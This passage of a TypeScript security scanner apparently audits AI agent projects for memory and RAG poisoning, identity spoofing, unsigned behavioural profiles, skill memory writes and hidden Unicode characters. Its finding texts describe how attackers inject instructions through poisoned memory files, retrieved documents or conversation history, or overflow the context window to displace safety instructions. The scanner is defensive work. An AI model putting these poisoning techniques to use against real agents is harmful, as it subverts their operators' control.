        } else if (hasAuth && hasAllowedOrigins) {
          findings.push({
            checkId: 'CVE-002',
            name: 'Control UI Origin Restrictions Configured',
            description: 'Control UI origin restrictions are configured',
            category: 'cve',
            severity: 'medium',
            passed: true,
            message: 'controlUi.allowedOrigins is configured',
            file: relativePath,
            fixable: false,
            fix: 'No action needed',
            guidance: 'Origin restrictions prevent cross-origin attacks against the control UI. Your configuration is correctly limiting allowed origins.',
          });
        }
      } catch {
        continue;
      }
    }

    return findings;
  }

  /**
   * Recursively find source files (.ts, .js, .mjs, .cjs, .tsx, .jsx)
   * Skips node_modules, .git, hidden directories, and dist unless the run
   * includes it (`ScanOptions.includeDist`, #1010)
   */
  private async findSourceFiles(
    dir: string,
    baseDir: string,
    depth: number = 0
  ): Promise<string[]> {
    if (depth > 10) return [];

    const sourceExtensions = new Set(['.ts', '.js', '.mjs', '.cjs', '.tsx', '.jsx']);
    const skipDirs = new Set(['node_modules', '.git', ...(this.includeDist ? [] : [DIST_DIR])]);
    const files: string[] = [];

    let entries;
    try {
      entries = await fs.readdir(dir, { withFileTypes: true });
    } catch {
      return files;
    }

    for (const entry of entries) {
      const fullPath = path.join(dir, entry.name);

      // Validate path is within directory (no path traversal)
      if (!this.isPathWithinDirectory(fullPath, baseDir)) {
        continue;
      }

      if (entry.isDirectory()) {
        // Skip node_modules, dist, .git, and hidden directories
        if (skipDirs.has(entry.name)) continue;
        if (entry.name.startsWith('.')) continue;

        // Skip symlinks to prevent path traversal
        try {
          const stats = await fs.lstat(fullPath);
          if (stats.isSymbolicLink()) continue;
        } catch {
          continue;
        }

        const subFiles = await this.findSourceFiles(fullPath, baseDir, depth + 1);
        files.push(...subFiles);
      } else if (entry.isFile()) {
        const ext = path.extname(entry.name).toLowerCase();
        if (sourceExtensions.has(ext)) {
          files.push(fullPath);
        }
      }
    }

    return files;
  }

  /**
   * Walk a directory recursively and return files matching the given extensions.
   * Skips node_modules, .git, hidden directories, and dist unless the run
   * includes it (`ScanOptions.includeDist`, #1010).
   */
  private async walkDirectory(
    dir: string,
    extensions: string[],
    depth: number = 0,
    maxDepth: number = 10
  ): Promise<string[]> {
    if (depth > maxDepth) return [];

    const extSet = new Set(extensions.map((e) => e.toLowerCase()));
    const skipDirs = new Set(['node_modules', '.git', '__pycache__', '.venv', ...(this.includeDist ? [] : [DIST_DIR])]);
    const files: string[] = [];

    let entries;
    try {
      entries = await fs.readdir(dir, { withFileTypes: true });
    } catch {
      return files;
    }

    for (const entry of entries) {
      const fullPath = path.join(dir, entry.name);

      if (entry.isSymbolicLink()) continue;

      if (entry.isDirectory()) {
        if (skipDirs.has(entry.name)) continue;
        if (entry.name.startsWith('.')) continue;
        const subFiles = await this.walkDirectory(fullPath, extensions, depth + 1, maxDepth);
        files.push(...subFiles);
      } else if (entry.isFile()) {
        const ext = path.extname(entry.name).toLowerCase();
        if (extSet.has(ext)) {
          files.push(fullPath);
        }
      }
    }

    return files;
  }

  /**
   * #1273 — the `.ts`/`.js` files the source checks read (`readSourceCheckDir`),
   * as paths relative to `targetDir`.
   *
   * One walk of the scanned tree per run, shared by every site: `walkDirectory`
   * (no symlink followed; `node_modules`, `.git` and hidden directories never
   * entered; depth bound 10), then every path under a `DECODE_SKIP_DIRS`
   * directory dropped, which removes `build/`, and `dist/` whatever
   * `includeDist` says: opting these checks into `dist/` is a change of its
   * own. The promise is memoized rather than its result, so checks that ask
   * while the walk is running share it. Outside a scan nothing is memoized: a caller
   * that changes the tree between two direct calls gets a fresh walk.
   *
   * Top-level files come first, in listing order, so a record that cites the
   * first matching file still cites the top-level one it cited before the
   * checks read below the top level.
   */
  private sourceCheckFiles(targetDir: string): Promise<string[]> {
    const memo = activeScanRuns.getStore()?.get(this)?.sourceCheckFiles;
    const walked = memo?.get(targetDir);
    if (walked) return walked;
    const selection = this.walkDirectory(targetDir, SOURCE_CHECK_EXTENSIONS, 0, 10).then((files) => {
      const rels = files
        .map((file) => path.relative(targetDir, file))
        .filter((rel) => !rel.split(path.sep).slice(0, -1).some((dir) => DECODE_SKIP_DIRS.has(dir)));
      return [...rels.filter((rel) => !rel.includes(path.sep)), ...rels.filter((rel) => rel.includes(path.sep))];
    });
    memo?.set(targetDir, selection);
    return selection;
  }

  /**
   * Check for memory/context poisoning risks
   * Detects patterns that could allow attackers to poison agent memory or conversation context
   */
  private async checkMemoryPoisoning(targetDir: string, _autoFix: boolean): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // MEM-001: Unvalidated memory persistence
    // Check for memory/context files that accept external input without validation
    const memoryFiles = ['memory.json', 'context.json', '.memory', 'agent-memory.json', 'conversation-history.json'];
    for (const memFile of memoryFiles) {
      const filePath = path.join(targetDir, memFile);
      try {
        const content = await fs.readFile(filePath, 'utf-8');
        // Check if memory file is world-writable or contains unvalidated external refs
        if (content.includes('$ref') || content.includes('__proto__') || content.includes('constructor')) {
          findings.push({
            checkId: 'MEM-001',
            name: 'Unvalidated memory persistence',
            description: 'Memory file contains prototype pollution vectors or unvalidated external references that could be exploited to inject malicious context',
            category: 'memory-poisoning',
            severity: 'high',
            passed: false,
            message: `Memory file ${memFile} contains potentially dangerous patterns ($ref, __proto__, constructor)`,
            fixable: false,
            file: memFile,
            fix: 'Sanitize all memory entries before persistence. Remove __proto__ and constructor keys. Validate $ref URIs.',
            guidance: 'Prototype pollution via __proto__ or constructor can alter object behavior. External $ref URIs can load malicious content into agent memory at runtime.',
          });
        }
      } catch { /* file doesn't exist - skip */ }
    }

    // MEM-002: No memory integrity verification
    // Check if conversation/memory files have integrity checks
    const configFiles = ['agent-config.json', 'config.json', 'settings.json', '.agent.json'];
    for (const cfgFile of configFiles) {
      const filePath = path.join(targetDir, cfgFile);
      try {
        const content = await fs.readFile(filePath, 'utf-8');
        const config = JSON.parse(content);
        if (config.memory || config.context || config.conversationHistory) {
          const hasIntegrity = config.memoryIntegrity || config.contextVerification ||
                             config.memory?.signatureVerification || config.memory?.hashValidation;
          if (!hasIntegrity) {
            findings.push({
              checkId: 'MEM-002',
              name: 'No memory integrity verification',
              description: 'Agent configuration enables memory/context persistence without integrity verification. An attacker with file access could inject malicious context.',
              category: 'memory-poisoning',
              severity: 'medium',
              passed: false,
              message: `${cfgFile} enables memory persistence without integrity checks`,
              fixable: false,
              file: cfgFile,
              fix: 'Enable memory integrity verification: add hash validation or signature checks for persisted context.',
              guidance: 'Without integrity checks, an attacker with file access can modify persisted memory to inject malicious instructions that the agent will trust on reload.',
            });
          }
        }
      } catch { /* skip */ }
    }

    // MEM-003: Context window overflow risk
    // Check for agents that load large context without size limits
    for (const cfgFile of configFiles) {
      const filePath = path.join(targetDir, cfgFile);
      try {
        const content = await fs.readFile(filePath, 'utf-8');
        const config = JSON.parse(content);
        if (config.contextWindow || config.maxTokens || config.memory) {
          const hasLimits = config.maxContextSize || config.contextWindow?.maxSize ||
                           config.memory?.maxEntries || config.memory?.maxSize;
          if (!hasLimits) {
            findings.push({
              checkId: 'MEM-003',
              name: 'No context size limits',
              description: 'Agent loads context/memory without size limits. An attacker could craft inputs that overflow the context window, pushing safety instructions out of scope.',
              category: 'memory-poisoning',
              severity: 'medium',
              passed: false,
              message: `${cfgFile} has no context size limits configured`,
              fixable: false,
              file: cfgFile,
              fix: 'Set explicit context size limits: maxContextSize, memory.maxEntries, or memory.maxSize.',
              guidance: 'Without size limits, an attacker can craft inputs that overflow the context window, pushing safety instructions out of scope and taking over agent behavior.',
            });
          }
        }
      } catch { /* skip */ }
    }

    // MEM-004: Shared memory without isolation
    // Check for multi-agent setups with shared memory
    const multiAgentFiles = ['agents.json', 'orchestrator.json', 'multi-agent.json', '.agents'];
    for (const maFile of multiAgentFiles) {
      const filePath = path.join(targetDir, maFile);
      try {
        const content = await fs.readFile(filePath, 'utf-8');
        const config = JSON.parse(content);
        const agents = config.agents || config.workers || [];
        if (Array.isArray(agents) && agents.length > 1) {
          const sharedMem = config.sharedMemory || config.shared?.memory || config.commonContext;
          if (sharedMem) {
            const hasIsolation = sharedMem.isolation || sharedMem.sandboxed || sharedMem.perAgent;
            if (!hasIsolation) {
              findings.push({
                checkId: 'MEM-004',
                name: 'Shared memory without isolation',
                description: 'Multiple agents share memory without isolation boundaries. A compromised agent could poison the shared context to influence other agents.',
                category: 'memory-poisoning',
                severity: 'high',
                passed: false,
                message: `${maFile} configures shared memory for ${agents.length} agents without isolation`,
                fixable: false,
                file: maFile,
                fix: 'Enable memory isolation: set sharedMemory.isolation=true or use per-agent memory scopes.',
                guidance: 'Shared memory without isolation lets a compromised agent poison context used by all other agents. Use per-agent scopes to prevent cross-agent influence.',
              });
            }
          }
        }
      } catch { /* skip */ }
    }

    // MEM-005: Conversation history injection
    // Check source files for patterns that build prompts from unvalidated history
    try {
      const srcDir = path.join(targetDir, 'src');
      const srcExists = await fs.access(srcDir).then(() => true).catch(() => false);
      if (srcExists) {
        const files = await this.walkDirectory(srcDir, [...JS_FAMILY_EXTENSIONS, '.py']);
        for (const file of this.capFiles(files, 50, 'mem-005-source', ['MEM'], 'source files under src/')) {
          try {
            const content = await fs.readFile(file, 'utf-8');
            const lines = content.split('\n');
            for (let i = 0; i < lines.length; i++) {
              const line = lines[i];
              // Detect direct concatenation of history into system prompts
              if ((line.includes('systemPrompt') || line.includes('system_prompt') || line.includes('system_message')) &&
                  (line.includes('history') || line.includes('previousMessages') || line.includes('conversation'))) {
                if (!line.includes('sanitize') && !line.includes('validate') && !line.includes('filter')) {
                  findings.push({
                    checkId: 'MEM-005',
                    name: 'Conversation history injection',
                    description: 'System prompt includes unvalidated conversation history. An attacker could craft messages in history that inject instructions into the system prompt.',
                    category: 'memory-poisoning',
                    severity: 'high',
                    passed: false,
                    message: 'System prompt concatenates unvalidated conversation history',
                    fixable: false,
                    file: path.relative(targetDir, file),
                    line: i + 1,
                    fix: 'Sanitize conversation history before including in system prompts. Strip instruction-like patterns.',
                    guidance: 'Unvalidated conversation history concatenated into system prompts enables indirect prompt injection. Attackers can craft messages that inject instructions.',
                  });
                  break; // One finding per file
                }
              }
            }
          } catch { /* skip unreadable */ }
        }
      }
    } catch { /* skip */ }

    return findings;
  }

  /**
   * Check for RAG (Retrieval-Augmented Generation) poisoning risks
   * Detects patterns that could allow attackers to inject malicious content into RAG pipelines
   */
  private async checkRAGPoisoning(targetDir: string, _autoFix: boolean): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // RAG-001: Unvalidated retrieval sources
    const ragConfigFiles = ['rag.json', 'retrieval.json', 'vector-store.json', 'embeddings.json'];
    for (const ragFile of ragConfigFiles) {
      const filePath = path.join(targetDir, ragFile);
      try {
        const content = await fs.readFile(filePath, 'utf-8');
        const config = JSON.parse(content);
        const sources = config.sources || config.dataSources || config.indices || [];
        if (Array.isArray(sources)) {
          for (const source of sources) {
            const sourceUrl = source.url || source.endpoint || source.uri || '';
            if (sourceUrl && !source.verified && !source.trustedSource && !source.signatureCheck) {
              findings.push({
                checkId: 'RAG-001',
                name: 'Unvalidated RAG retrieval source',
                description: 'RAG pipeline retrieves from an unverified source. An attacker who controls the source could inject malicious content into agent responses.',
                category: 'rag-poisoning',
                severity: 'high',
                passed: false,
                message: `RAG source ${sourceUrl} has no verification or trust validation`,
                fixable: false,
                file: ragFile,
                fix: 'Add source verification: set trustedSource=true only for validated endpoints, or enable signatureCheck.',
                guidance: 'Unverified RAG sources can be compromised to inject malicious instructions into agent context. Verify sources with signatures or explicit trust markers.',
              });
            }
          }
        }
      } catch { /* skip */ }
    }

    // RAG-002: No content sanitization in retrieval pipeline
    //
    // Context gate (hma#108): the original check matched keyword
    // substrings anywhere on a line, which fires on data-catalog string
    // literals like `description: "...store and retrieve context..."`. Real
    // retrieval code is shaped like a CallExpression — a retriever method
    // call or a prompt-assembly template concat. Require that shape before
    // firing. Classification: (a) preserved-detection FP-suppress.
    //
    // POSITIVE shapes (still fire):
    //   - `vectorStore.similaritySearch(q)` / `.retrieve(q)` / `.vectorSearch(q)`
    //   - `query_engine.query(...)` / `retriever.get(...)`
    //   - ``prompt = `...${retrievedDoc}` `` / `systemPrompt += context`
    //
    // NEGATIVE shapes (suppress):
    //   - `description: "store and retrieve context across conversations"`
    //   - Markdown/doc strings mentioning retrieval concepts
    const RETRIEVAL_CALL_RE = /(?:\.(?:retrieve|vectorSearch|vector_search|similaritySearch|similarity_search|get|query|invoke|ainvoke|get_relevant_documents|aget_relevant_documents)\s*\()|(?:\bquery_engine\s*\.\s*\w+\s*\()|(?:\bretriever\s*\.\s*\w+\s*\()/;
    // Accept any non-whitespace RHS: covers Python f-strings (`prompt = f"..."`),
    // bare concat (`context += retrieved`), template literals, and string
    // concat. The outer filter already requires a retrieval keyword on the
    // same line, so plain-constant assignments like `const prompt = 'hi';`
    // never reach this gate.
    const PROMPT_ASSIGN_RE = /\b(?:prompt|systemPrompt|userPrompt|context|augmented|ragContext|retrievedContext)\s*[+]?=\s*\S/;
    // Data-string shape: `identifier: "..."` or `"identifier": "..."` as the
    // entire line (trimmed). Only quoted scalars count as data — template
    // literals (backticks) are code, not data. Each quote alternative allows
    // the OPPOSITE quote character inside the value, so catalog lines like
    // `longDescription: "Use 'retrieve' to get context (see docs)."` are
    // recognized as pure data (adversarial-review lock against the #108
    // bypass where an internal single-quote broke the generic `[^"']*`).
    const DATA_STRING_LINE_RE = /^\s*["']?\w+["']?\s*:\s*(?:"[^"]*"|'[^']*'),?\s*$/;
    try {
      const srcDir = path.join(targetDir, 'src');
      const srcExists = await fs.access(srcDir).then(() => true).catch(() => false);
      if (srcExists) {
        const files = await this.walkDirectory(srcDir, [...JS_FAMILY_EXTENSIONS, '.py']);
        for (const file of this.capFiles(files, 50, 'rag-source', ['RAG'], 'source files under src/')) {
          try {
            const content = await fs.readFile(file, 'utf-8');
            const lines = content.split('\n');
            for (let i = 0; i < lines.length; i++) {
              const line = lines[i];
              if ((line.includes('retrieve') || line.includes('vectorSearch') || line.includes('similarity_search') ||
                   line.includes('query_engine')) &&
                  (line.includes('context') || line.includes('prompt') || line.includes('augment'))) {
                // Context gate: suppress pure data-string property lines
                // (catalog entries, docstrings). Any line with a function call
                // or a prompt-like assignment falls through to the original
                // sanitization check — preserves detection on embedded
                // retrieval calls like `{ prompt: \`${retrieve(x)}\` }`.
                const isRetrievalCall = RETRIEVAL_CALL_RE.test(line);
                const isPromptAssembly = PROMPT_ASSIGN_RE.test(line);
                const isDataString = DATA_STRING_LINE_RE.test(line);
                const hasFunctionCall = line.includes('(');
                if (isDataString) continue;
                if (!isRetrievalCall && !isPromptAssembly && !hasFunctionCall) continue;
                // Check surrounding lines for sanitization
                const surroundingLines = lines.slice(Math.max(0, i - 3), Math.min(lines.length, i + 4)).join(' ');
                if (!surroundingLines.includes('sanitize') && !surroundingLines.includes('validate') &&
                    !surroundingLines.includes('filter') && !surroundingLines.includes('escape')) {
                  findings.push({
                    checkId: 'RAG-002',
                    name: 'No RAG content sanitization',
                    description: 'Retrieved content is passed to the LLM without sanitization. Poisoned documents could inject instructions into the prompt.',
                    category: 'rag-poisoning',
                    severity: 'high',
                    passed: false,
                    message: 'Retrieved content flows to LLM without sanitization',
                    fixable: false,
                    file: path.relative(targetDir, file),
                    line: i + 1,
                    fix: 'Sanitize retrieved content before including in prompts. Strip instruction-like patterns and markup.',
                    guidance: 'Poisoned documents in a vector store can contain prompt injections that override agent behavior when retrieved. Sanitize before including in prompts.',
                  });
                  break;
                }
              }
            }
          } catch { /* skip */ }
        }
      }
    } catch { /* skip */ }

    // RAG-003: Public-writable vector store
    for (const ragFile of ragConfigFiles) {
      const filePath = path.join(targetDir, ragFile);
      try {
        const content = await fs.readFile(filePath, 'utf-8');
        const config = JSON.parse(content);
        if (config.writeAccess === 'public' || config.allowPublicIngestion || config.openIngestion) {
          findings.push({
            checkId: 'RAG-003',
            name: 'Public-writable vector store',
            description: 'Vector store allows public write access. An attacker could insert poisoned documents that will be retrieved and influence agent responses.',
            category: 'rag-poisoning',
            severity: 'critical',
            passed: false,
            message: `${ragFile} allows public write access to vector store`,
            fixable: false,
            file: ragFile,
            fix: 'Restrict vector store write access. Require authentication for document ingestion.',
            guidance: 'Public-writable vector stores let anyone inject poisoned documents. These documents are retrieved by the agent and can influence its responses and behavior.',
          });
        }
      } catch { /* skip */ }
    }

    // RAG-004: No provenance tracking on retrieved content
    for (const ragFile of ragConfigFiles) {
      const filePath = path.join(targetDir, ragFile);
      try {
        const content = await fs.readFile(filePath, 'utf-8');
        const config = JSON.parse(content);
        if (config.sources || config.dataSources || config.indices) {
          if (!config.provenance && !config.sourceTracking && !config.metadata?.trackSource) {
            findings.push({
              checkId: 'RAG-004',
              name: 'No provenance tracking',
              description: 'RAG pipeline does not track provenance of retrieved content. Without provenance, poisoned content cannot be traced back to its source.',
              category: 'rag-poisoning',
              severity: 'medium',
              passed: false,
              message: `${ragFile} has no content provenance tracking`,
              fixable: false,
              file: ragFile,
              fix: 'Enable provenance tracking: set sourceTracking=true to track which source each document came from.',
              guidance: 'Without provenance tracking, poisoned content cannot be traced to its source during incident response. Source tracking enables rapid identification and removal.',
            });
          }
        }
      } catch { /* skip */ }
    }

    return findings;
  }

  /**
   * Check for agent identity spoofing risks
   * Detects missing or weak agent identity verification
   */
  private async checkAgentIdentity(targetDir: string, _autoFix: boolean): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // AIM-001: No agent identity declaration
    const identityFiles = ['agent-card.json', '.well-known/agent-card.json', 'agent.json', '.well-known/agent.json', 'aim.json', '.well-known/aim.json'];
    let hasIdentity = false;
    for (const idFile of identityFiles) {
      const filePath = path.join(targetDir, idFile);
      try {
        await fs.access(filePath);
        hasIdentity = true;

        const content = await fs.readFile(filePath, 'utf-8');
        const config = JSON.parse(content);

        // AIM-002: Identity without cryptographic binding
        // Skip if authentication is explicitly declared as "none" (local/CLI tools with no network identity).
        const hasExplicitNoAuth = config.authentication?.type === 'none';
        if ((config.agentId || config.name || config.identity) && !hasExplicitNoAuth) {
          if (!config.publicKey && !config.keyId && !config.jwk && !config.x509) {
            // Soften to MEDIUM inside examples/templates/docs/samples —
            // these are schema demonstrations, not production identities.
            // An insecure example still teaches insecure practice, so we
            // report (not skip) but lower the alarm.
            // Check both the relative file path AND targetDir, because
            // the scanner only looks for agent-card.json at the scan
            // root — when the user scans `.../examples/my-agent/`,
            // idFile is just `agent-card.json` with no example marker,
            // but targetDir itself carries it.
            const isExample = isExamplePath(idFile) || isExamplePath(targetDir);
            findings.push({
              checkId: 'AIM-002',
              name: 'Identity without cryptographic binding',
              description: 'Agent declares an identity but has no cryptographic key binding. Any agent could claim this identity without proof.',
              category: 'identity-spoofing',
              severity: isExample ? 'medium' : 'high',
              passed: false,
              message: isExample
                ? `${idFile} is an example/template — identity schema shown without cryptographic key binding`
                : `${idFile} declares identity without cryptographic key binding`,
              fixable: false,
              file: idFile,
              fix: 'hackmyagent fix-all --with-aim — signs skills, heartbeats, and agent DNA with AIM keys so tamper detection works on every scan.',
              guidance: 'Without cryptographic binding, any agent can impersonate this identity. Ed25519 key pairs provide proof of identity through digital signatures.',
            });
          }
        }

        // AIM-003: No identity verification endpoint
        if (config.agentId || config.identity) {
          if (!config.verificationEndpoint && !config.oidcIssuer && !config.wellKnown) {
            findings.push({
              checkId: 'AIM-003',
              name: 'No identity verification endpoint',
              description: 'Agent identity has no verification endpoint. Other agents cannot verify this agent\'s identity claims.',
              category: 'identity-spoofing',
              severity: 'medium',
              passed: false,
              message: `${idFile} has no identity verification endpoint (verificationEndpoint, oidcIssuer, or wellKnown)`,
              fixable: false,
              file: idFile,
              fix: 'Add a verification endpoint: verificationEndpoint URL or oidcIssuer for federated identity.',
              guidance: 'Without a verification endpoint, other agents and registries cannot verify identity claims. This enables identity spoofing in multi-agent systems.',
            });
          }
        }
      } catch { /* skip */ }
    }

    // Also check package.json or A2A agent card
    if (!hasIdentity) {
      try {
        const pkgPath = path.join(targetDir, 'package.json');
        const pkgContent = await fs.readFile(pkgPath, 'utf-8');
        const pkg = JSON.parse(pkgContent);
        // A keyword marks an agent project by its parts, not by the letters
        // it contains: see `keywordNamesAgentProject`.
        const agentKeyword = Array.isArray(pkg.keywords) && pkg.keywords.some(keywordNamesAgentProject);
        if (pkg.agentCard || pkg.a2a || agentKeyword) {
          findings.push({
            checkId: 'AIM-001',
            name: 'No agent identity declaration',
            description: 'Project appears to be an AI agent but has no formal identity declaration. Without identity, the agent cannot be verified by other agents or registries.',
            category: 'identity-spoofing',
            severity: 'medium',
            passed: false,
            message: 'Agent project has no identity declaration file (agent-card.json, agent.json, aim.json)',
            fixable: false,
            file: 'package.json',
            fix: 'hackmyagent fix-all --with-aim — signs skills, heartbeats, and agent DNA with AIM keys so tamper detection works on every scan.',
            guidance: 'Without a formal identity declaration, the agent cannot be verified by other agents, registries, or trust frameworks. Creates an Ed25519 key pair with audit logging.',
          });
        }
      } catch { /* skip */ }
    }

    return findings;
  }

  /**
   * Check for agent DNA/behavioral fingerprint forgery risks
   * Detects integrity issues with agent behavioral profiles
   */
  private async checkAgentDNA(targetDir: string, _autoFix: boolean): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // DNA-001: No behavioral fingerprint
    const dnaFiles = ['agent-dna.json', '.well-known/agent-dna.json', '.agent-dna', 'behavioral-profile.json'];
    const soulFileNames = ['SOUL.md', 'system-prompt.md', '.cursorrules', 'CLAUDE.md'];
    let hasDna = false;
    let hasSoul = false;
    let foundSoulFile = '';

    for (const dnaFile of dnaFiles) {
      try {
        await fs.access(path.join(targetDir, dnaFile));
        hasDna = true;

        const content = await fs.readFile(path.join(targetDir, dnaFile), 'utf-8');
        const config = JSON.parse(content);

        // DNA-002: Unsigned behavioral profile
        // Require an actual VALUE (hash bytes or signature), not a method descriptor.
        // A string like `verificationMethod: "sha256"` describes HOW to hash but
        // contains no hash value an auditor could verify — it does not count.
        const looksLikeHashValue = (v: unknown): boolean => {
          if (typeof v === 'string') {
            // SHA-256 hex = 64 chars, base64 = 43, "sha256:<hex>" = 71. Require ≥ 32.
            return v.length >= 32;
          }
          if (typeof v === 'object' && v !== null) {
            const obj = v as Record<string, unknown>;
            return looksLikeHashValue(obj.value) || looksLikeHashValue(obj.hash) ||
              looksLikeHashValue(obj.signature) || looksLikeHashValue(obj.digest);
          }
          return false;
        };
        const hasHashOrSig =
          looksLikeHashValue(config.signature) ||
          looksLikeHashValue(config.hash) ||
          looksLikeHashValue(config.contentHash) ||
          looksLikeHashValue(config.behavioralProfile?.contentHash) ||
          looksLikeHashValue(config.behavioralProfile?.signature) ||
          looksLikeHashValue(config.integrityPolicy?.contentHash) ||
          looksLikeHashValue(config.integrityPolicy?.signature);
        if (!hasHashOrSig) {
          findings.push({
            checkId: 'DNA-002',
            name: 'Unsigned behavioral profile',
            description: 'Agent DNA/behavioral profile exists but is not signed. An attacker could modify the profile to change agent behavior without detection.',
            category: 'agent-dna',
            severity: 'high',
            passed: false,
            message: `${dnaFile} has no signature or content hash`,
            fixable: false,
            file: dnaFile,
            fix: 'hackmyagent fix-all --with-aim — signs skills, heartbeats, and agent DNA with AIM keys so tamper detection works on every scan.',
            guidance: 'Unsigned behavioral profiles can be silently modified to change agent behavior. Cryptographic signatures enable tamper detection on every load.',
          });
        }

        // DNA-003: No behavioral drift detection
        // Require a real policy value, not just `driftDetection: true`. A boolean
        // toggle without a threshold or baseline cannot actually detect drift —
        // it asserts an intention without configuring the mechanism.
        const isPolicyObject = (v: unknown): boolean =>
          typeof v === 'object' && v !== null && Object.keys(v as object).length > 0;
        const hasDriftDetection =
          (typeof config.baselineHash === 'string' && config.baselineHash.length >= 32) ||
          typeof config.driftThreshold === 'number' ||
          typeof config.integrityPolicy?.driftThreshold === 'number' ||
          isPolicyObject(config.integrityPolicy?.driftDetection) ||
          isPolicyObject(config.monitoringPolicy) ||
          (config.monitoringEnabled === true && (config.monitoringEndpoint || config.monitoringWebhook));
        if (!hasDriftDetection) {
          findings.push({
            checkId: 'DNA-003',
            name: 'No behavioral drift detection',
            description: 'Agent DNA has no drift detection configured. Gradual behavioral changes would go undetected.',
            category: 'agent-dna',
            severity: 'medium',
            passed: false,
            message: `${dnaFile} has no behavioral drift detection (baselineHash, driftThreshold, monitoring)`,
            fixable: false,
            file: dnaFile,
            fix: 'Enable behavioral drift detection: set baselineHash and driftThreshold for continuous monitoring.',
            guidance: 'Without drift detection, gradual behavioral changes (prompt drift, personality shifts) go unnoticed. A baseline hash detects any deviation from expected behavior.',
          });
        }
      } catch { /* skip */ }
    }

    for (const soulFile of soulFileNames) {
      try {
        await fs.access(path.join(targetDir, soulFile));
        hasSoul = true;
        if (!foundSoulFile) foundSoulFile = soulFile;
      } catch { /* skip */ }
    }

    // If agent has a SOUL/system prompt but no DNA fingerprint
    if (hasSoul && !hasDna) {
      // Check if this is actually an agent project
      try {
        const pkgPath = path.join(targetDir, 'package.json');
        const pkgContent = await fs.readFile(pkgPath, 'utf-8');
        const pkg = JSON.parse(pkgContent);
        if (pkg.agentCard || pkg.a2a || pkg.keywords?.some((k: string) => k.includes('agent'))) {
          findings.push({
            checkId: 'DNA-001',
            name: 'No behavioral fingerprint',
            description: 'Agent has behavioral instructions (SOUL.md/system prompt) but no behavioral fingerprint. Without a fingerprint, behavioral integrity cannot be verified.',
            category: 'agent-dna',
            severity: 'medium',
            passed: false,
            message: 'Agent has behavioral instructions but no DNA fingerprint file',
            fixable: false,
            file: foundSoulFile || 'SOUL.md',
            fix: 'Create agent-dna.json with contentHash of SOUL.md, baselineHash, and signature for integrity verification.',
            guidance: 'A behavioral fingerprint enables continuous integrity verification of agent instructions. Without it, modifications to SOUL.md cannot be detected.',
          });
        }
      } catch { /* skip */ }
    }

    return findings;
  }

  /**
   * Check for skill-based memory manipulation risks
   */
  private async checkSkillMemory(targetDir: string, _autoFix: boolean): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // SKILL-MEM-001: Skills with memory write access
    // Check SKILL.md for memory manipulation patterns
    try {
      const skillMdPath = path.join(targetDir, 'SKILL.md');
      const content = await fs.readFile(skillMdPath, 'utf-8');
      const lowerContent = content.toLowerCase();

      if ((lowerContent.includes('memory') || lowerContent.includes('context') || lowerContent.includes('state')) &&
          (lowerContent.includes('write') || lowerContent.includes('modify') || lowerContent.includes('update') || lowerContent.includes('set'))) {
        if (!lowerContent.includes('read-only') && !lowerContent.includes('readonly') && !lowerContent.includes('immutable')) {
          findings.push({
            checkId: 'SKILL-MEM-001',
            name: 'Skill with unrestricted memory access',
            description: 'A skill declares memory/context write capabilities without explicit restrictions. A malicious skill could manipulate agent memory to alter future behavior.',
            category: 'skill-memory',
            severity: 'high',
            passed: false,
            message: 'SKILL.md declares memory write access without read-only constraints',
            fixable: false,
            file: 'SKILL.md',
            fix: 'Restrict skill memory access: declare explicit read-only or scoped-write permissions in SKILL.md.',
            guidance: 'Skills with unrestricted memory write access can poison agent context, alter future responses, or plant persistent backdoors that survive restarts.',
          });
        }
      }
    } catch { /* no SKILL.md */ }

    // Check skills directory for memory manipulation patterns
    try {
      const skillsDir = path.join(targetDir, 'skills');
      const dirExists = await fs.access(skillsDir).then(() => true).catch(() => false);
      if (dirExists) {
        const files = await this.walkDirectory(skillsDir, [...JS_FAMILY_EXTENSIONS, '.py', '.md']);
        for (const file of this.capFiles(files, 30, 'skill-mem-skills', ['SKILL-MEM'], 'files under skills/')) {
          try {
            const content = await fs.readFile(file, 'utf-8');
            if ((content.includes('writeMemory') || content.includes('setContext') ||
                 content.includes('updateState') || content.includes('persistMemory')) &&
                !content.includes('readOnly') && !content.includes('read_only')) {
              findings.push({
                checkId: 'SKILL-MEM-001',
                name: 'Skill with unrestricted memory access',
                description: 'Skill file contains memory write operations without read-only guards.',
                category: 'skill-memory',
                severity: 'high',
                passed: false,
                message: 'Skill writes to agent memory without restrictions',
                fixable: false,
                file: path.relative(targetDir, file),
                fix: 'Add read-only guards or scope memory writes to skill-specific namespaces.',
                guidance: 'Unrestricted memory writes from skills can alter agent state across all contexts. Scope writes to skill-specific namespaces to prevent cross-skill interference.',
              });
              break; // One per skill dir
            }
          } catch { /* skip */ }
        }
      }
    } catch { /* skip */ }

    return findings;
  }

  /**
   * Check for Unicode steganography attacks (GlassWorm detection)
   * Detects invisible codepoints, decoder patterns, eval on empty strings,
   * and tag character block presence in source files.
   */
  private async checkUnicodeSteganography(
    targetDir: string,
    _autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];
    // Scan expanded file types beyond JS/TS (configs, docs, and Python are attack surfaces too)
    const stegoExtensions = ['.ts', '.js', '.mjs', '.cjs', '.tsx', '.jsx', '.py', '.md', '.txt', '.yaml', '.yml', '.json', '.toml'];
    const sourceFiles = await this.walkDirectory(targetDir, stegoExtensions);

    for (const filePath of sourceFiles) {
      const relativePath = path.relative(targetDir, filePath);
      let rawBuffer: Buffer;
      try {
        rawBuffer = await fs.readFile(filePath);
      } catch {
        continue;
      }

      // Skip files larger than MAX_FILE_SIZE
      if (rawBuffer.length > MAX_FILE_SIZE) continue;

      // UNICODE-STEGO-001: Invisible Codepoint Detection
      // Scan for:
      //   - Variation selectors U+FE00-FE0F (UTF-8: EF B8 80-8F)
      //   - Variation Selectors Supplement U+E0100-E01EF and unassigned U+E01F0-E01FF
      //     (UTF-8: F3 A0 84 80 - F3 A0 87 BF)
      //   - Zero-width chars: U+200B (E2 80 8B), U+200C (E2 80 8C), U+200D (E2 80 8D)
      //   - Mid-file BOM: U+FEFF (EF BB BF) -- skip offset 0
